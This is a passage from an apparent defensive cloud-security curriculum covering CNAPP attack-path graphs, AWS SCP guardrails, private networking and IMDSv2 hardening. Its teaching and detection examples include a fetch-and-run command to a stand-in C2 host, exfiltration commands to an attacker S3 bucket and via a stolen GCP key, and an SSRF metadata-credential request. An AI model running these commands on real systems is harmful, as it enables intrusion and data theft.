      "Scan disk snapshots without agents. Run lightweight workload sensors. Build graphs that connect exposure across layers. Then find and cut risky combinations of public exposure, CVEs, secrets, and sensitive data.",
    mentalModel:
      "A flat list of CVEs overwhelms teams because severity scores ignore reachability and blast radius. Cloud-Native Application Protection Platforms (CNAPPs) join Cloud Workload Protection (CWPP) signals (packages, CVEs, plaintext secrets, runtime processes) with cloud control-plane topology (ingress routes, IAM trusts, KMS keys, DSPM tags). Teams then fix the choke points. Those are the spots where an internet-exposed vulnerability, an over-privileged identity, and high-value data link together.",
    instantExamples: {
      small:
        "A CNAPP graph collapses 400 raw CVEs to 1 critical path (`Internet -> SG 0.0.0.0/0:443 -> EC2 with reachable HTTP CVE -> web-role ssm:SendCommand -> prod DB`), showing that dropping `ssm:SendCommand` breaks the chain.",
      tricky:
        "Removing an EC2 instance's public IP looks private on paper, yet an internet-facing ALB target group or a public GitHub runner with `ssm:SendCommand` still leaves the workload reachable from the internet.",
    },
    standards: [
      "NIST SP 800-190 (Application Container Security)",
      "CISA BOD 26-04 (Exposure-Driven Risk)",
      "MITRE ATT&CK Cloud Matrix (IaaS / Containers)",
      "OWASP Top 10:2025 A02 (Security Misconfiguration)",
    ],
    subtopics: [
      {
        title: "Agentless Snapshot Scanning vs. Runtime CWPP Sensors",
        explanation:
          "Agentless CWPP mounts EBS/VM disk snapshots out-of-band to inventory OS/language packages and leaked secrets with zero host CPU impact. Runtime sensors (eBPF agents) complement snapshots by detecting in-memory payloads, reverse shells, and ephemeral container activity.",
        keyMechanism:
          "Out-of-band snapshot inspection covers 100% of persistent VMs/images while runtime agents monitor live syscalls and process trees.",
        example:
          "Agentless EBS snapshot scanning discovers a leaked `STRIPE_SECRET_KEY` in `/opt/app/.env` across 500 VMs with zero CPU hit, while an eBPF runtime sensor catches a memory-only `/dev/shm` beacon that never touches EBS.",
      },
      {
        title: "Toxic Combination Correlation Across Four Planes",
        explanation:
          "CNAPP graph engines flag toxic combinations only when multiple risk conditions align: external network exposure (ALB/public IP), an exploitable CVE or plaintext credential, an overly permissive IAM role or SSH key, and reachability to crown-jewel data.",
        keyMechanism:
          "Graph queries join network reachability, vulnerability reachability, IAM effective permissions, and DSPM data sensitivity.",
        example:
          "A Critical OpenSSL CVE on an isolated internal batch VM scores Low priority, while a High CVE on a public-ALB pod carrying a `s3:GetObject` role to a PII-tagged bucket triggers an immediate P1 toxic-combination alert.",
      },
      {
        title: "Choke-Point Remediation & Blast-Radius Severing",
        explanation:
          "Instead of patching hundreds of low-impact hosts equally, attack-path analysis identifies single choke points (such as one shared IAM role or overly broad security group) whose removal severs dozens of high-risk paths at once.",
        keyMechanism:
          "Betweenness centrality on the identity-network-data graph highlights minimal policy edits with maximum risk reduction.",
        example:
          "Graph centrality shows 38 attack paths share one over-broad `shared-ops-role`; removing `ssm:SendCommand` from that single role cuts 38 toxic paths in one Terraform commit before patching 38 hosts.",
      },
      {
        title: "Detecting Plaintext Secrets & Runtime Drift in Workloads",
        explanation:
          "CWPP scanners parse .env files, config maps, bash history, and container layers for hardcoded cloud keys or database URIs, while drift detection alerts when a running container installs packages or modifies binaries post-deploy.",
        keyMechanism:
          "Filesystem entropy/signature scanning pairs with overlayfs upper-dir/runtime process monitoring.",
        example:
          "CWPP flags `POSTGRES_URL=postgres://admin:P@ss...` baked into layer 4 of an image and fires a drift alert when a live container runs `apt-get install nmap`, modifying the overlayfs upper layer.",
      },
    ],
    practicalExample: {
      title: "Severing a Cross-Layer Toxic Attack Path in Cloud Infrastructure",
      scenario:
        "An internet-facing EC2 web instance has an unpatched HTTP library CVE, runs with a broad instance profile allowing ssm:SendCommand and s3:GetObject on customer backups, and stores a hardcoded DB admin token on disk.",
      vulnerableOrAttack: {
        language: "hcl",
        filename: "toxic-combination-path.tf",
        code: `# Graph Path: Internet -> SG(0.0.0.0/0:443) -> Web EC2 (CVE + .env secret)
#             -> Instance Profile (Admin/SSM) -> Crown Jewel RDS/S3
resource "aws_security_group" "web_sg" {
  ingress {
    from_port   = 443
    to_port     = 443
    protocol    = "tcp"
    cidr_blocks = ["0.0.0.0/0"] # Directly exposed EC2 without WAF/ALB isolation
  }
}

resource "aws_iam_role_policy" "web_role" {
  role = aws_iam_role.web.id
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [{
      Effect   = "Allow"
      Action   = ["s3:GetObject", "ssm:SendCommand"]
      Resource = "*"
    }]
  })
}`,
        annotation:
          "An RCE on the public EC2 reads the local `.env` secret or steals the instance role to pivot via SSM to internal DB hosts and exfiltrate S3 backups.",
      },
      hardenedOrDefense: {
        language: "hcl",
        filename: "severed-attack-path.tf",
        code: `# Choke-point fixes: 1) Private subnet behind ALB/WAF, 2) Scoped role (no SSM/S3 *), 3) KMS-backed Secrets Manager
resource "aws_security_group" "web_sg" {
  ingress {
    from_port       = 8443
    to_port         = 8443
    protocol        = "tcp"
    security_groups = [aws_security_group.alb_waf_sg.id] # No direct internet ingress
  }
}

resource "aws_iam_role_policy" "web_role" {
  role = aws_iam_role.web.id
  policy = jsonencode({
    Version = "2012-10-17"
    Statement = [
      {
        Effect   = "Allow"
        Action   = ["secretsmanager:GetSecretValue"]
        Resource = aws_secretsmanager_secret.app_db_ro.arn
      },
      {
        Effect   = "Allow"
        Action   = ["kms:Decrypt"]
        Resource = aws_kms_key.secrets_cmk.arn
        Condition = {
          StringEquals = {
            "kms:ViaService" = "secretsmanager.us-east-1.amazonaws.com"
          }
        }
      }
    ]
  })
}`,
        annotation:
          "Placing compute behind an ALB/WAF, removing `ssm:SendCommand` and `s3:*`, and scoping Secrets Manager plus `kms:Decrypt` (`kms:ViaService`) to a read-only secret severs the lateral and data-plane edges while ensuring CMK-encrypted secrets still decrypt at runtime.",
      },
      walkthrough: [
        "Ingest cloud resource topology, snapshot vulnerability/secret findings, and DSPM labels into an attack-path graph (e.g., Cartography or CNAPP).",
        "Query for paths starting at internet-exposed ingress, passing through an exploitable CVE or secret, and terminating at sensitive data or admin IAM roles.",
        "Remediate choke points first: restrict security group ingress to ALB/WAF, drop lateral IAM permissions like `ssm:SendCommand`, and rotate plaintext secrets into KMS-backed Secrets Manager (pairing `GetSecretValue` with `kms:ViaService`-scoped `kms:Decrypt`).",
        "Deploy lightweight eBPF sensors (Stage 5 #78) on runtime nodes to catch fileless or post-snapshot compromises.",
      ],
    },
    caveats: [
      {
        title: "Agentless Snapshot Scanners Miss Fileless Memory & Ephemeral Pods",
        detail:
          "Snapshots only see persistent disk blocks at scan intervals; short-lived serverless invocations, container tmpfs payloads, and memory-only C2 implants require runtime eBPF telemetry.",
        example:
          "An attacker exploits a 30-second Lambda or runs `curl http://c2.test/p | python3` in container RAM; the 6-hour EBS snapshot scan finishes with zero findings because nothing persisted to disk.",
      },
      {
        title: "Cross-Account Snapshot Scanner Roles Are High-Value Targets",
        detail:
          "A centralized CNAPP scanner granted `ec2:CreateSnapshot` and `kms:Decrypt` across every production account becomes a crown-jewel pivot if misconfigured; isolate scanner roles with strict `ExternalId` and KMS key constraints.",
        example:
          "A scanner role trusting `Principal: { AWS: \"arn:aws:iam::999988887777:root\" }` without `sts:ExternalId` allows a confused-deputy tenant in a multi-tenant SaaS scanner to snapshot and decrypt another customer's database volume.",
      },
      {
        title: "Periodic Graph Syncs Go Stale in Rapidly Auto-Scaling Estates",
        detail:
          "Polling-only CNAPP graphs updated every 12-24 hours miss short-lived spot nodes, ephemeral Fargate tasks, and temporary IAM escalations; combine scheduled snapshots with event-driven CloudTrail and Kubernetes admission ingestion.",
        example:
          "A 24-hour CNAPP poll misses a spot EC2 instance spun up at 02:00 with `0.0.0.0/0:22`, compromised at 02:18, and terminated by autoscaling at 03:00.",
      },
    ],
    edgeCases: [
      {
        title: "Indirect Internet Exposure via Load Balancers or Exposed CI Runners",
        scenario:
          "Removing a VM's public IP appears to close direct exposure, yet an internet-facing ALB target group or a compromised CI runner holding `AssumeRole`/`SSM` permissions still exposes the workload.",
        mitigation:
          "Model ALB listeners, API Gateways, and CI/CD federation trusts as graph entry nodes alongside direct public IPs.",
        example:
          "EC2 instance `i-0a1b` has `PublicIpAddress: null`, yet `aws_lb_target_group_attachment` routes `https://api.corp.test/*` from an internet-facing ALB straight to `i-0a1b:8080`.",
      },
      {
        title: "Container Base-Image CVEs Never Loaded at Runtime",
        scenario:
          "A disk scan flags 80 critical CVEs in unused CLI packages inside a bloated base image, drowning out 2 actively loaded vulnerable libraries.",
        mitigation:
          "Combine CWPP package scanning with eBPF runtime loaded-library verification (reachability) and migrate to distroless images (Stage 5 #75).",
        example:
          "Trivy flags `CVE-2024-XXXX` in `/usr/lib/libxml2.so` inside a `debian:12` image, yet `lsof` and eBPF library-load tracing prove the Go binary never `mmap`s `libxml2.so` at runtime.",
      },
      {
        title: "Stale Runtime Credentials Persisting After Secret Rotation",
        scenario:
          "Rotating a leaked credential discovered by CWPP fails to evict an attacker if long-lived database sessions or cached STS tokens remain valid.",
        mitigation:
          "Pair secret rotation with active session revocation (e.g., IAM `RevokeOldSessions` policy) and short-lived dynamic database credentials.",
        example:
          "Rotating a leaked IAM access key and database password fails to kick out an intruder whose active PostgreSQL TCP session and 12-hour STS session token (`aws:TokenIssueTime` unrevoked) remain valid.",
      },
    ],
    detection: [
      {
        source: "CNAPP Attack-Path Graph Engine (Cartography / Neo4j / Security Hub)",
        signal:
          "Newly materialized multi-hop paths linking external ingress (`0.0.0.0/0` SG, public ALB, or API Gateway) through a host with a CISA KEV / reachable CVE or plaintext secret to `ssm:SendCommand`, `iam:PassRole`, or DSPM-classified buckets.",
        example:
          "Neo4j query `MATCH (i:Internet)-[:CAN_REACH]->(e:EC2Instance)-[:HAS_CVE {kev:true}]->()-[:ASSUMES]->(r:IAMRole {can_ssm:true}) RETURN e.id, r.arn` yields `i-09f3a -> arn:aws:iam::111122223333:role/web-role`.",
      },
      {
        source: "Agentless Snapshot & Image Scanners (Trivy / AWS Inspector)",
        signal:
          "High-entropy credential hits (AWS keys, DB connection strings, `.env` secrets) on mounted EBS snapshots or container layers, and newly disclosed exploitable CVEs in packages confirmed loaded at runtime.",
        example:
          "Trivy snapshot finding: `CRITICAL aws-access-key-id in /srv/api/.env:14 (AKIA...REDACTED)` alongside `Inspector: CVE-2025-XXXX EXPLOITABLE in loaded libhttp.so`.",
      },
      {
        source: "Runtime eBPF & CloudTrail Correlation (GuardDuty Runtime / Tetragon)",
        signal:
          "Unexpected post-deploy binary execution (`curl`, `aws`, `nc`, or binaries written to `/tmp`) correlated within minutes with `sts:GetCallerIdentity`, `ssm:SendCommand`, or `secretsmanager:ListSecrets` from the same instance role.",
        example:
          "GuardDuty `Execution:Runtime/NewBinaryExecuted` (`/tmp/x`) on `i-09f3a` correlated 42 seconds later with CloudTrail `eventName: \"SendCommand\"` invoked by `assumed-role/web-role/i-09f3a`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Deploy Cartography (open-source Neo4j cloud graph) + Trivy locally against a synthetic or sandbox cloud account, query a toxic path linking public ingress, CVEs/secrets, and `ssm:SendCommand`/`s3:*`, then sever the choke point and confirm the path disappears.",
      tools: ["Cartography", "Trivy", "AWS Security Hub", "Neo4j"],
      verificationSteps: [
        "Run a Cypher graph query against the initial unhardened topology and verify it surfaces the toxic path `Internet -> web_sg(0.0.0.0/0) -> EC2(CVE/secret) -> web_role(ssm:SendCommand/s3:*) -> CrownJewel`.",
        "Apply the hardened ALB/WAF security group and scoped Secrets Manager + KMS policy, re-ingest the graph, and confirm the same Cypher query returns zero paths.",
        "Run `trivy fs` / `trivy image` against workload artifacts and confirm zero plaintext AWS keys, `.env` passwords, or high-entropy secrets remain.",
        "Execute an unexpected binary (such as `curl` or `nc`) inside a local test container monitored by an eBPF runtime sensor and verify a runtime drift alert fires with workload attribution.",
      ],
    },
    relatedIds: [71, 73, 78, 107],
  },
  {
    id: 73,
    slug: "73-cloud-guardrails-private-networking",
    stageId: 5,
    title: "Cloud Organizational Guardrails & Private Networking",
    type: "Defensive",
    difficulty: "Intermediate",
    summary:
      "Set org-level rules that teams cannot override: AWS Service Control Policies (SCPs), Azure Policy, and GCP VPC Service Controls. Keep compute in private subnets and control outbound traffic.",
    mentalModel:
      "Under delivery pressure, teams cannot always configure least privilege and private networking. Organizational guardrails set hard limits. No account admin can turn them off. Examples are CloudTrail blocks and public bucket blocks. Private networking removes public IPs from compute. It sends outbound traffic through inspected VPC endpoints and DNS firewalls. Then compromised hosts cannot freely send data out.",
    instantExamples: {
      small:
        "Attaching an AWS SCP with `Effect: \"Deny\"` on `cloudtrail:StopLogging` makes even `AdministratorAccess` fail with `AccessDeniedException: ... explicit deny in a service control policy`.",
      tricky:
        "A private EC2 host with zero `0.0.0.0/0` route can still exfiltrate gigabytes to an attacker's public AWS account through a default S3 VPC Gateway Endpoint unless the endpoint policy enforces `aws:ResourceOrgID`.",
    },
    standards: [
      "CIS Multi-Account Landing Zone / AWS Foundations",
      "NIST SP 800-207 (Zero Trust Network Architecture)",
      "CSA Cloud Security Architecture",
      "CWE-284 (Improper Access Control)",
    ],
    subtopics: [
      {
        title: "AWS SCPs, RCPs, Azure Policy / PIM & GCP Org Policies",
        explanation:
          "Service Control Policies (SCPs) and Resource Control Policies (RCPs) cap the maximum permissions any principal or resource in an AWS OU can exercise, blocking teams from disabling security logs, launching unapproved regions, or exposing storage publicly. Azure pairs Azure Policy guardrails with Privileged Identity Management (PIM) for time-bound just-in-time admin elevation, while GCP enforces hierarchical Organization Policies.",
        keyMechanism:
          "Control-plane authorization intersects identity/resource policies with org-level deny guardrails; explicit Deny at the org layer overrides any local Admin grant.",
        example:
          "An AWS OU SCP denies `ec2:RunInstances` unless `ec2:MetadataHttpTokens = required`, while Azure PIM requires MFA + ticket justification for 1-hour `Contributor` elevation instead of standing admin roles.",
      },
      {
        title: "Private Subnets, PrivateLink & Zero-Public-IP Compute",
        explanation:
          "Place VMs, databases, and Kubernetes worker nodes exclusively in private subnets with no public IPv4/IPv6 addresses. Admin access flows through Session Manager (SSM) or Identity-Aware Proxy (IAP) rather than exposed port 22/3389 bastions.",
        keyMechanism:
          "VPC route tables omit direct 0.0.0.0/0 Internet Gateway routes; service-to-service calls traverse private VPC endpoints (PrivateLink / Private Service Connect).",
        example:
          "An EKS worker in `10.40.2.0/24` has no public IP and no IGW route; engineers open an audited shell via `aws ssm start-session --target i-01234` over the private `com.amazonaws.us-east-1.ssm` Interface Endpoint.",
      },
      {
        title: "VPC Egress Filtering & DNS Firewalling",
        explanation:
          "Route private subnet egress through centralized inspection firewalls or AWS Network Firewall / Route 53 DNS Firewall to block unapproved external domains, crypto-mining pools, and raw IP egress.",
        keyMechanism:
          "Stateful SNI/HTTP/DNS domain allowlists inspect outbound flows before NAT Gateways forward packets to the internet.",
        example:
          "Route 53 Resolver DNS Firewall allows only `*.amazonaws.com` and `pypi.org` for build subnets, returning `NXDOMAIN` when a compromised package queries `c2.evil-drop.xyz`.",
      },
      {
        title: "GCP VPC Service Controls (VPC-SC) Data Perimeters",
        explanation:
          "Even with valid stolen IAM credentials, GCP VPC Service Controls deny API calls to Cloud Storage or BigQuery unless the request originates inside the authorized service perimeter or passes explicit context-aware ingress rules.",
        keyMechanism:
          "API control plane enforces a virtual perimeter around multi-tenant managed Google APIs independent of IAM role bindings.",
        example:
          "An attacker steals a service account JSON key from CI and runs `gsutil cp gs://prod-finance-gcs/ledger.csv .` from a home IP; VPC-SC rejects the call with `Request is prohibited by organization's policy`.",
      },
    ],
    practicalExample: {
      title: "Enforcing Organization-Wide AWS Guardrails with SCPs",
      scenario:
        "Even with account-level IAM guidelines, a local AdministratorAccess user in a workload account can disable CloudTrail, launch instances without IMDSv2, or create public KMS/S3 shares unless blocked by an Organization SCP.",
      vulnerableOrAttack: {
        language: "json",
        filename: "default-aws-full-access-scp.json",
        code: `{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "AllowAllActions",
      "Effect": "Allow",
      "Action": "*",
      "Resource": "*"
    }
  ]
}`,
        annotation:
          "The default FullAWSAccess SCP imposes zero ceiling; any local Admin role can disable logging, bypass IMDSv2, or operate in unmonitored cloud regions.",
      },
      hardenedOrDefense: {
        language: "json",
        filename: "hardened-org-guardrail-scp.json",
        code: `{
  "Version": "2012-10-17",
  "Statement": [
    {
      "Sid": "ProtectSecurityTelemetryAndOrgLeave",
      "Effect": "Deny",
      "Action": [
        "cloudtrail:StopLogging",
        "cloudtrail:DeleteTrail",
        "cloudtrail:UpdateTrail",
        "cloudtrail:PutEventSelectors",
        "guardduty:DeleteDetector",
        "guardduty:UpdateDetector",
        "organizations:LeaveOrganization"
      ],
      "Resource": "*"
    },
    {
      "Sid": "RequireIMDSv2OnLaunchAndBlockDowngrade",
      "Effect": "Deny",
      "Action": [
        "ec2:RunInstances",
        "ec2:ModifyInstanceMetadataOptions"
      ],
      "Resource": "arn:aws:ec2:*:*:instance/*",
      "Condition": {
        "StringNotEqualsIfExists": {
          "ec2:MetadataHttpTokens": "required"
        }
      }
    },
    {
      "Sid": "BlockIMDSv2AccountDefaultDowngrade",
      "Effect": "Deny",
      "Action": "ec2:ModifyInstanceMetadataDefaults",
      "Resource": "*",
      "Condition": {
        "StringNotEqualsIfExists": {
          "ec2:MetadataHttpTokens": "required"
        }
      }
    },
    {
      "Sid": "RestrictApprovedRegions",
      "Effect": "Deny",
      "NotAction": [
        "iam:*",
        "sts:*",
        "cloudfront:*",
        "route53:*",
        "organizations:*",
        "support:*"
      ],
      "Resource": "*",
      "Condition": {
        "StringNotEquals": {
          "aws:RequestedRegion": ["us-east-1", "eu-west-1"]
        },
        "BoolIfExists": {
          "aws:PrincipalIsAWSService": "false"
        }
      }
    }
  ]
}`,
        annotation:
          "Blocks CloudTrail/GuardDuty blinding (including `UpdateTrail` and `PutEventSelectors`), enforces IMDSv2 via `StringNotEqualsIfExists` on both launch and `ModifyInstanceMetadataOptions`/`ModifyInstanceMetadataDefaults` to prevent post-launch downgrades, and restricts regions while sparing global services and AWS service principals.",
      },
      walkthrough: [
        "Apply baseline SCPs (or Azure Policy initiatives with PIM) to workload OUs before provisioning application accounts, leaving zero workloads inside the Management Account.",
        "Enable account-wide S3 Block Public Access, default EBS encryption, and IMDSv2 account defaults across all regions via Control Tower or Terraform.",
        "Move compute into private subnets using VPC Interface/Gateway Endpoints and replace SSH bastions with SSM Session Manager or GCP IAP.",
        "Add egress domain filtering via DNS Firewall and attach VPC Endpoint Policies restricting access to `aws:PrincipalOrgID` and `aws:ResourceOrgID`.",
      ],
    },
    caveats: [
      {
        title: "Region-Lock SCPs Without Global Service Exclusions Break IAM and STS",
        detail:
          "Global services like IAM, STS, Route53, CloudFront, Organizations, and Support operate in `us-east-1`; omitting them from `NotAction` or forgetting `aws:PrincipalIsAWSService` in a region-restriction SCP breaks deployments and AWS-managed integrations.",
        example:
          "Restricting `aws:RequestedRegion` to `eu-west-1` without exempting `iam:*` and `sts:*` in `NotAction` breaks every `iam:CreateRole` call because IAM endpoints always execute in `us-east-1`.",
      },
      {
        title: "SCPs Do Not Restrict the Organization Management Account",
        detail:
          "AWS explicitly exempts the management account from SCP enforcement; treat it strictly as an administrative billing/org plane with zero application workloads.",
        example:
          "Running a shared Jenkins server inside the AWS Management Account lets a compromised build job run `cloudtrail:StopLogging` cleanly despite an Org-wide Deny SCP attached to Root.",
      },
      {
        title: "SCP 5,120-Byte Size Limit & Attachment Quota Per OU",
        detail:
          "Each AWS SCP document is capped at 5,120 bytes (excluding whitespace) and at most 5 SCPs can attach directly to an OU or account; sprawling per-service deny lists hit quotas quickly, so consolidate rules with compact condition keys and offload workload-specific limits to IAM Permissions Boundaries and RCPs.",
        example:
          "Adding a 6th SCP to the `Production` OU fails with `MaxPolicyTypeAttachmentLimitExceededException`, forcing teams to merge compact condition-based SCPs and move app-specific caps into Permissions Boundaries.",
      },
    ],
    edgeCases: [
      {
        title: "Data Exfiltration via Unrestricted S3 VPC Gateway Endpoints",
        scenario:
          "An EC2 instance in a private subnet with zero internet route can still upload stolen database dumps through a standard S3 Gateway Endpoint directly to an attacker's external AWS bucket in the same region.",
        mitigation:
          "Attach an S3 VPC Endpoint Policy requiring `aws:ResourceOrgID` and `aws:PrincipalOrgID` to match your AWS Organization, and enforce Resource Control Policies (RCPs).",
        example:
          "Inside an air-gapped private subnet, an attacker runs `aws s3 cp /tmp/customers.sql s3://attacker-drop-us-east-1/` using the default `Principal: \"*\", Resource: \"*\"` S3 Gateway Endpoint policy.",
      },
      {
        title: "GCP VPC Service Controls Dry-Run Bypassed by Broad Egress Rules",
        scenario:
          "Teams quiet VPC-SC dry-run violations by adding wildcard egress rules (`ANY_IDENTITY` to external projects), inadvertently opening an exfiltration tunnel out of the perimeter.",
        mitigation:
          "Lint VPC-SC egress/ingress YAML definitions in CI to reject `ANY_IDENTITY` or external projects without explicit security approval.",
        example:
          "Adding an egress rule with `identityType: ANY_IDENTITY` and `to.resources: [\"projects/*\"]` to silence dry-run alerts lets any compromised VM exfiltrate BigQuery tables to an external attacker GCP project.",
      },
      {
        title: "Cross-Account External Principal Bypassing Identity-Only SCPs",
        scenario:
          "An SCP limits internal IAM users, but an anonymous or external AWS account policy attached directly to an S3 bucket or KMS key still grants external access.",
        mitigation:
          "Pair SCPs with AWS Resource Control Policies (RCPs) and org-wide S3 Block Public Access so resource policies cannot trust external principals.",
        example:
          "An SCP blocks internal roles from calling `s3:GetObject` on sensitive buckets, yet an external AWS account (`arn:aws:iam::999988887777:root`) granted access in the bucket policy still downloads objects until blocked by an RCP.",
      },
    ],
    detection: [
      {
        source: "AWS CloudTrail & AWS Organizations Audit Logs",
        signal:
          "`AccessDenied` events containing `explicit deny in a service control policy` (or `resource control policy`), plus any `organizations:DetachPolicy`, `organizations:UpdatePolicy`, or `organizations:MoveAccount` calls in the management account outside change tickets.",
        example:
          "CloudTrail records `errorCode: \"AccessDenied\", errorMessage: \"... with an explicit deny in a service control policy\"` on `cloudtrail:StopLogging`, or `eventName: \"DetachPolicy\"` from the management account.",
      },
      {
        source: "VPC Flow Logs & Route 53 Resolver DNS Firewall Logs",
        signal:
          "Rejected outbound flows (`action=REJECT`) to external IPs, DNS Firewall `BLOCK` hits for C2/mining/DGA domains, or unexpected egress from private subnets hitting an Internet Gateway (`igw-*`) indicating route-table drift.",
        example:
          "Flow log shows `10.40.2.19 198.51.100.88 51420 4444 6 ... REJECT OK` paired with DNS Firewall log `firewall_rule_action: \"BLOCK\", query_name: \"pool.minexmr.com.\"`.",
      },
      {
        source: "GCP Cloud Audit Logs (VPC-SC) & Azure Activity / Policy Logs",
        signal:
          "`vpcServiceControlsUniqueIdentifier` / `SECURITY_POLICY_VIOLATED` dry-run or enforced denial records on Cloud Storage/BigQuery APIs, and Azure Policy `NonCompliant` transitions or `Microsoft.Authorization/policyAssignments/delete` actions.",
        example:
          "GCP Audit Log emits `violationReason: \"NO_MATCHING_ACCESS_LEVEL\"`, `vpcServiceControlsUniqueIdentifier: \"a9f2...\"` on `storage.objects.get` from external IP `203.0.113.55`.",
      },
    ],
    handsOnPractice: {
      labIdea:
        "Model a two-subnet VPC in Terraform with private compute, an S3 Gateway Endpoint constrained by `aws:ResourceOrgID`, an egress DNS firewall blocklist, and SCP/policy checks via Checkov or OPA against a sandbox member account.",
      tools: ["Terraform", "AWS Organizations / Azure Policy", "GCP VPC-SC", "Checkov"],
      verificationSteps: [
        "Before attaching the SCP in a sandbox member account, run `checkov -d .` on an unhardened VPC/endpoint plan and confirm an admin role can launch or downgrade EC2 to `HttpTokens=optional`.",
        "Attach the hardened SCP and verify both `ec2:RunInstances` with `HttpTokens=optional` and `ec2:ModifyInstanceMetadataOptions` downgrade fail with an explicit SCP `AccessDenied` error.",
        "Inspect private compute subnet route tables to confirm zero routes point directly to an Internet Gateway (`igw-*`).",
        "From inside the private subnet, attempt to access an external S3 bucket outside your Organization and verify the S3 VPC Endpoint Policy denies the request.",
      ],
    },
    relatedIds: [51, 71, 74, 87],
  },
  {
    id: 74,
    slug: "74-aws-imdsv2-serverless-hardening",
    stageId: 5,
    title: "AWS IMDSv2 Enforcement & Serverless Hardening",
    type: "Defensive",
    difficulty: "Advanced",
    summary:
      "Require session metadata tokens (IMDSv2) with tight hop limits on compute nodes. Secure the ECS and container credential endpoints. Harden serverless triggers, IAM roles, and secret injection.",
    mentalModel:
      "Cloud metadata endpoints sit at link-local addresses, such as 169.254.169.254. Any local process or server-side request forgery (SSRF) bug can reach them. IMDSv2 breaks simple GET-based SSRF. The client must send a PUT handshake with a custom header (X-aws-ec2-metadata-token-ttl-seconds). The service drops packets whose IP TTL exceeds the hop limit. But IMDSv2 does not stop local RCE. It also does not protect ECS task metadata GET endpoints (169.254.170.2). Serverless apps shift risk to unauthenticated event triggers and plaintext environment secrets.",
    instantExamples: {
      small:
        "Setting `http_tokens = \"required\"` makes an unauthenticated SSRF `GET http://169.254.169.254/latest/meta-data/iam/security-credentials/` return `401 Unauthorized` instead of temporary AWS keys.",
      tricky:
        "Even with IMDSv2 required and `hop_limit = 1`, a container started with `hostNetwork: true` shares the host network namespace (0 L3 hops), so local RCE still receives the `TTL=1` `PUT` token and steals the EC2 node role.",
    },
    standards: [
      "OWASP Top 10:2025 A01 (Broken Access Control / SSRF)",
      "OWASP Serverless Top 10",
      "CIS AWS Foundations Benchmark",
      "CWE-918 (Server-Side Request Forgery)",
    ],
    subtopics: [
      {
        title: "IMDSv2 Session Tokens & IP Hop-Limit Mechanics",
        explanation:
          "IMDSv2 rejects metadata requests lacking an `X-aws-ec2-metadata-token` obtained via an HTTP `PUT` call carrying `X-aws-ec2-metadata-token-ttl-seconds`. Setting `http_put_response_hop_limit = 1` sets the IP TTL of the IMDS `PUT` response packet to `1`, so the host bridge or NAT router decrements TTL to `0` and drops the token response before it can traverse back into a bridged container or downstream reverse proxy.",
        keyMechanism:
          "Requires stateful `PUT` + custom header capability plus `TTL=1` response-packet locality, defeating standard `GET` SSRF and proxy forwarding.",
        example:
          "A `PUT /latest/api/token` with `X-aws-ec2-metadata-token-ttl-seconds: 21600` returns a token packet with IP `TTL=1`; on a bridged Docker container (`docker0`), the host kernel decrements `TTL` to `0` and drops the reply before the container sees it.",
      },
      {
        title: "Residual Risks: Local RCE, Container Hop Limit & ECS 169.254.170.2",
        explanation:
          "Any attacker with local RCE can perform the `PUT` handshake directly, and containers sharing a bridge network with `hop_limit = 2` receive the host instance role token. Furthermore, the ECS task credentials endpoint (`http://169.254.170.2$AWS_CONTAINER_CREDENTIALS_RELATIVE_URI`) uses a `GET` endpoint authenticated by a per-task URI path rather than IMDSv2 `PUT` tokens, whereas EKS Pod Identity Agent (`169.254.170.23`) validates a projected `Authorization` token from disk.",
        keyMechanism:
          "Use IRSA / EKS Pod Identity or scoped ECS task roles alongside SSRF egress validation (Stage 1 #14) instead of treating IMDSv2 as a sole boundary.",
        example:
          "An SSRF bug inside an ECS task that can read environment variables or guess paths hits `GET http://169.254.170.2/v2/credentials/<uuid>` without any `PUT` handshake, because ECS task metadata does not use IMDSv2 tokens.",
      },
      {
        title: "Serverless Trigger & Function URL Authentication",
        explanation:
          "Lambda Function URLs, API Gateway routes, and S3/SQS event triggers often default to overly permissive invocation policies or unauthenticated access. Enforce AWS_IAM or JWT authorizers and validate event schemas to prevent event-injection attacks.",
        keyMechanism:
          "Explicit resource-based policies with aws:SourceArn / aws:SourceAccount prevent confused-deputy triggers.",
        example:
          "Changing `aws_lambda_function_url.authorization_type` from `NONE` to `AWS_IAM` rejects anonymous `curl https://<id>.lambda-url.us-east-1.on.aws/` with `403 Forbidden` unless signed with SigV4.",
      },
      {
        title: "Eliminating Secrets from Lambda Environment Variables",
        explanation:
          "Anyone with lambda:GetFunctionConfiguration or read access to CloudFormation/Terraform state can read plaintext secrets stored in Lambda environment variables. Fetch short-lived secrets at runtime via KMS-backed Secrets Manager or SSM Parameter Store extensions.",
        keyMechanism:
          "AWS Parameters and Secrets Lambda Extension caches decrypted secrets in memory per execution environment rather than static env vars.",
        example:
          "Replacing `DB_PASSWORD` with `DB_SECRET_ARN` lets the Lambda function fetch the decrypted value from `http://localhost:2773/secretsmanager/get?secretId=...` using header `X-Aws-Parameters-Secrets-Token: $AWS_SESSION_TOKEN`.",
      },
    ],
    practicalExample: {
      title: "Enforcing IMDSv2 Hop Limit 1 and Hardening Lambda Triggers & Secrets",
      scenario:
        "An EC2 Launch Template leaves IMDSv1 optional (http_tokens = optional), while a companion Lambda exposes an unauthenticated Function URL and stores its database password in plaintext environment variables.",
      vulnerableOrAttack: {
        language: "hcl",
        filename: "insecure-imds-and-lambda.tf",
        code: `resource "aws_launch_template" "app_nodes" {
  name_prefix = "app-"
  metadata_options {
    http_endpoint               = "enabled"
    http_tokens                 = "optional" # Allows IMDSv1 GET SSRF!
    http_put_response_hop_limit = 2          # Allows bridged containers to query host role
  }
}

resource "aws_lambda_function_url" "webhook" {
  function_name      = aws_lambda_function.processor.function_name
  authorization_type = "NONE" # Public unauthenticated endpoint
}

resource "aws_lambda_function" "processor" {
  function_name = "order-processor"
  role          = aws_iam_role.lambda_exec.arn
  environment {
    variables = {
      DB_PASSWORD = var.plaintext_db_password # Exposed via GetFunctionConfiguration
    }
  }
}`,
        annotation:
          "IMDSv1 allows single-GET SSRF credential theft, hop_limit=2 exposes the node role to containers, NONE exposes the Function URL publicly, and env vars leak credentials to read-only IAM users.",
      },
      hardenedOrDefense: {
        language: "hcl",
        filename: "hardened-imdsv2-and-lambda.tf",
        code: `resource "aws_launch_template" "app_nodes" {
  name_prefix = "app-"
  metadata_options {
    http_endpoint               = "enabled"
    http_tokens                 = "required" # Strictly enforce IMDSv2 PUT session tokens
    http_put_response_hop_limit = 1          # Response TTL=1 drops before bridged containers
  }
}

